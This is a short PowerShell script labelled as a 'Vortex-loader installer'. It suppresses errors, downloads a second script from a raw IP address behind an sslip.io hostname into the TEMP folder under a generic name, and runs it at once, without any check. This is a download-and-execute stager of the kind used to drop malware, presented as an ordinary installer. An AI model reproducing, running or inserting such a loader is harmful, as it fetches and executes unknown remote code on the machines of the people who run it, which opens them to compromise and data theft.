# Vortex-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Vortex-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Vortex-loader.ps1' -OutFile $p
& $p
